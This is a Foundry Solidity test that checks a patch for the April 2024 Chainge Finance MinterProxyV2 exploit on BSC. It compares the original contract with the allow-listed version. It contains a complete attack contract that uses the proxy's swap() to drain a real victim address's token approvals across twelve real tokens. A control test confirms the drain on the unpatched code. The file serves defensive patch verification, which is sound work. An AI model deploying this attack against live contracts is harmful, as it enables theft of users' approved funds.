// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "forge-std/Test.sol";

// Patch verification for the Chainge Finance MinterProxyV2 exploit (BSC, April 2024).
//
// The fix (patch/fix.diff): swap() only calls a `target` that the owner has put on an
// allow-list (`swapTargets`), instead of any address other than itself and zero. The
// patched runtime in patch/runtime/<address>.hex is the patched source (patch/src/...)
// compiled with the on-chain contract's exact compiler settings, immutables carried
// over; it is built by crypto-training's scripts/build-poc-patch.mjs and is the same
// code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2024-04-ChaingeFinance_exp --match-path test/ChaingeFinance_patch.sol -vv

interface IBEP20 {
    function balanceOf(address account) external view returns (uint256);
    function allowance(address owner, address spender) external view returns (uint256);
    function transfer(address to, uint256 amount) external returns (bool);
    function transferFrom(address from, address to, uint256 amount) external returns (bool);
}

interface IMinterProxyV2 {
    function swap(
        address tokenAddr,
        uint256 amount,
        address target,
        address receiveToken,
        address receiver,
        uint256 minAmount,
        bytes calldata callData,
        bytes calldata order
    ) external payable;
    function owner() external view returns (address);
    function swapTargets(address target) external view returns (bool);
    function setSwapTarget(address target, bool allowed) external;
}

IMinterProxyV2 constant PROXY = IMinterProxyV2(0x80a0D7A6FD2A22982Ce282933b384568E5c852bF);
address constant VICTIM = 0x8A4AA176007196D48d39C89402d3753c39AE64c1;
address constant USDT = 0x55d398326f99059fF775485246999027B3197955;

/// The DeFiHackLabs attack from test/ChaingeFinance_exp.sol (the test contract itself was
/// the fake token), moved into its own contract so it can run against both versions. Same
/// 12 tokens, same swap() arguments; drained tokens are forwarded to `receiver`.
contract ChaingeAttacker {
    address public immutable receiver;
    uint256 private fakeBalance;

    constructor(address _receiver) {
        receiver = _receiver;
    }

    function run() external {
        address[12] memory tokens = [
            address(0x55d398326f99059fF775485246999027B3197955), // USDT
            address(0x570A5D26f7765Ecb712C0924E4De545B89fD43dF), // SOL
            address(0x1CE0c2827e2eF14D5C4f29a091d735A204794041), // AVAX
            address(0xc748673057861a797275CD8A068AbB95A902e8de), // BabyDoge
            address(0xfb5B838b6cfEEdC2873aB27866079AC55363D37E), // FLOKI
            address(0x0Eb3a705fc54725037CC9e008bDede697f62F335), // ATOM
            address(0xb6C53431608E626AC81a9776ac3e999c5556717c), // TLOS
            address(0x9678E42ceBEb63F23197D726B29b1CB20d0064E5), // IOTX
            address(0x111111111117dC0aa78b770fA6A738034120C302), // 1INCH
            address(0xF8A0BF9cF54Bb92F17374d9e9A321E6a111a51bD), // LINK
            address(0x7130d2A12B9BCbFAe4f2634d864A1Ee1Ce3Ead9c), // BTCB
            address(0x2170Ed0880ac9A755fd29B2688956BD959F933F8) // ETH
        ];
        for (uint256 i = 0; i < tokens.length; i++) {
            _attack(tokens[i]);
        }
    }

    function _attack(address token) private {
        uint256 bal = IBEP20(token).balanceOf(VICTIM);
        uint256 allowed = IBEP20(token).allowance(VICTIM, address(PROXY));
        uint256 amount = bal < allowed ? bal : allowed;
        if (amount == 0) return;
        bytes memory transferFromData =
            abi.encodeWithSignature("transferFrom(address,address,uint256)", VICTIM, address(this), amount);
        // tokenAddr = receiveToken = receiver = this fake token; target = the REAL token.
        PROXY.swap(address(this), 1, token, address(this), address(this), 1, transferFromData, hex"00");
        uint256 got = IBEP20(token).balanceOf(address(this));
        if (got > 0) {
            (bool ok,) = token.call(abi.encodeWithSignature("transfer(address,uint256)", receiver, got));
            ok;
        }
    }

    // --- fake token surface MinterProxyV2 calls on tokenAddr / receiveToken ---
    function balanceOf(address) external view returns (uint256) {
        return fakeBalance;
    }

    function transfer(address, uint256) external pure returns (bool) {
        return true;
    }

    function allowance(address, address) external pure returns (uint256) {
        return type(uint256).max;
    }

    function approve(address, uint256) external pure returns (bool) {
        return true;
    }

    function transferFrom(address, address, uint256 amount) external returns (bool) {
        fakeBalance += amount;
        return true;
    }
}

/// Minimal ERC20 used as the output token of the honest swap.
contract OutToken {
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        return true;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        balanceOf[msg.sender] -= amount;
        balanceOf[to] += amount;
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        allowance[from][msg.sender] -= amount;
        balanceOf[from] -= amount;
        balanceOf[to] += amount;
        return true;
    }
}

/// A fixed-rate router standing in for an allow-listed DEX aggregator: pulls `amountIn`
/// of `tokenIn` from the caller (the proxy) and pays `amountOut` of `tokenOut` back.
contract MockRouter {
    function swapExact(address tokenIn, uint256 amountIn, address tokenOut, uint256 amountOut) external {
        require(IBEP20(tokenIn).transferFrom(msg.sender, address(this), amountIn), "router: pull failed");
        require(IBEP20(tokenOut).transfer(msg.sender, amountOut), "router: pay failed");
    }
}

contract ChaingeFinancePatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x80a0d7a6fd2a22982ce282933b384568e5c852bf.hex";
    address constant ATTACKER_EOA = 0x6eEc0F4c017AFe3DfAdF32b51339C37E9fD59dFb;
    address constant PROXY_OWNER = 0xcd66ae3529D74cD1D7185fe6882A3B80b791F875; // owner() at the fork block

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 37_880_387);
        vm.label(address(PROXY), "MinterProxyV2");
        vm.label(VICTIM, "Victim");
        vm.label(USDT, "USDT");
    }

    function _applyPatch() internal {
        vm.etch(address(PROXY), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// The offline fork snapshot (anvil_state.json) only holds the proxy slots the exploit
    /// read. The honest swap also reads `owner()` (slot 0) and `MAX_UINT256` (slot 5, used by
    /// safeApprove); fill them with their on-chain values at the fork block when missing.
    function _restoreUnwarmedSlots() internal {
        if (vm.load(address(PROXY), bytes32(uint256(0))) == bytes32(0)) {
            vm.store(address(PROXY), bytes32(uint256(0)), bytes32(uint256(uint160(PROXY_OWNER))));
        }
        if (vm.load(address(PROXY), bytes32(uint256(5))) == bytes32(0)) {
            vm.store(address(PROXY), bytes32(uint256(5)), bytes32(type(uint256).max));
        }
    }

    /// Control: on the original code the same attack drains the victim's USDT.
    function test_vulnerable_exploitDrainsApprovals() public {
        uint256 victimBefore = IBEP20(USDT).balanceOf(VICTIM);
        uint256 attackerBefore = IBEP20(USDT).balanceOf(ATTACKER_EOA);
        ChaingeAttacker attacker = new ChaingeAttacker(ATTACKER_EOA);
        attacker.run();
        uint256 stolen = IBEP20(USDT).balanceOf(ATTACKER_EOA) - attackerBefore;
        emit log_named_decimal_uint("vulnerable: victim USDT before", victimBefore, 18);
        emit log_named_decimal_uint("vulnerable: victim USDT after", IBEP20(USDT).balanceOf(VICTIM), 18);
        emit log_named_decimal_uint("vulnerable: attacker EOA gained USDT", stolen, 18);
        assertEq(stolen, 20_580_187_820_908_676_022_964, "attacker takes the victim's USDT");
        assertEq(IBEP20(USDT).balanceOf(VICTIM), victimBefore - stolen, "victim drained");
    }

    /// Patched: the same attack reverts at the target check; the victim keeps everything.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 victimBefore = IBEP20(USDT).balanceOf(VICTIM);
        uint256 allowanceBefore = IBEP20(USDT).allowance(VICTIM, address(PROXY));
        uint256 attackerBefore = IBEP20(USDT).balanceOf(ATTACKER_EOA);
        assertFalse(PROXY.swapTargets(USDT), "a token is not an allow-listed router");

        ChaingeAttacker attacker = new ChaingeAttacker(ATTACKER_EOA);
        vm.expectRevert(bytes("MP: target is invalid"));
        attacker.run();

        emit log_named_decimal_uint("patched: victim USDT before", victimBefore, 18);
        emit log_named_decimal_uint("patched: victim USDT after", IBEP20(USDT).balanceOf(VICTIM), 18);
        assertEq(IBEP20(USDT).balanceOf(VICTIM), victimBefore, "victim keeps its USDT");
        assertEq(IBEP20(USDT).allowance(VICTIM, address(PROXY)), allowanceBefore, "approval untouched");
        assertEq(IBEP20(USDT).balanceOf(ATTACKER_EOA), attackerBefore, "attacker gains nothing");
        assertEq(IBEP20(USDT).balanceOf(address(attacker)), 0, "attack contract gains nothing");
    }

    /// Patched: an honest user can still swap through a router the owner allow-listed,
    /// and only the owner can manage the allow-list.
    function test_patched_swapThroughAllowListedRouterWorks() public {
        _applyPatch();
        _restoreUnwarmedSlots();
        assertEq(PROXY.owner(), PROXY_OWNER);
        MockRouter router = new MockRouter();
        OutToken out = new OutToken();
        out.mint(address(router), 1_000e18);

        // Not allow-listed yet: rejected.
        bytes memory callData =
            abi.encodeCall(MockRouter.swapExact, (USDT, 100e18, address(out), 99e18));
        vm.prank(VICTIM);
        vm.expectRevert(bytes("MP: target is invalid"));
        PROXY.swap(USDT, 100e18, address(router), address(out), VICTIM, 99e18, callData, hex"00");

        // Only the owner can allow-list.
        vm.prank(makeAddr("stranger"));
        vm.expectRevert();
        PROXY.setSwapTarget(address(router), true);
        vm.prank(PROXY_OWNER);
        PROXY.setSwapTarget(address(router), true);
        assertTrue(PROXY.swapTargets(address(router)));

        // The victim swaps 100 of its own USDT for 99 OUT.
        uint256 usdtBefore = IBEP20(USDT).balanceOf(VICTIM);
        vm.prank(VICTIM);
        PROXY.swap(USDT, 100e18, address(router), address(out), VICTIM, 99e18, callData, hex"00");
        assertEq(IBEP20(USDT).balanceOf(VICTIM), usdtBefore - 100e18, "user paid 100 USDT");
        assertEq(out.balanceOf(VICTIM), 99e18, "user received 99 OUT");
        assertEq(IBEP20(USDT).balanceOf(address(router)), 100e18, "router received the USDT");
        assertEq(out.balanceOf(address(PROXY)), 0, "proxy keeps nothing");
    }
}
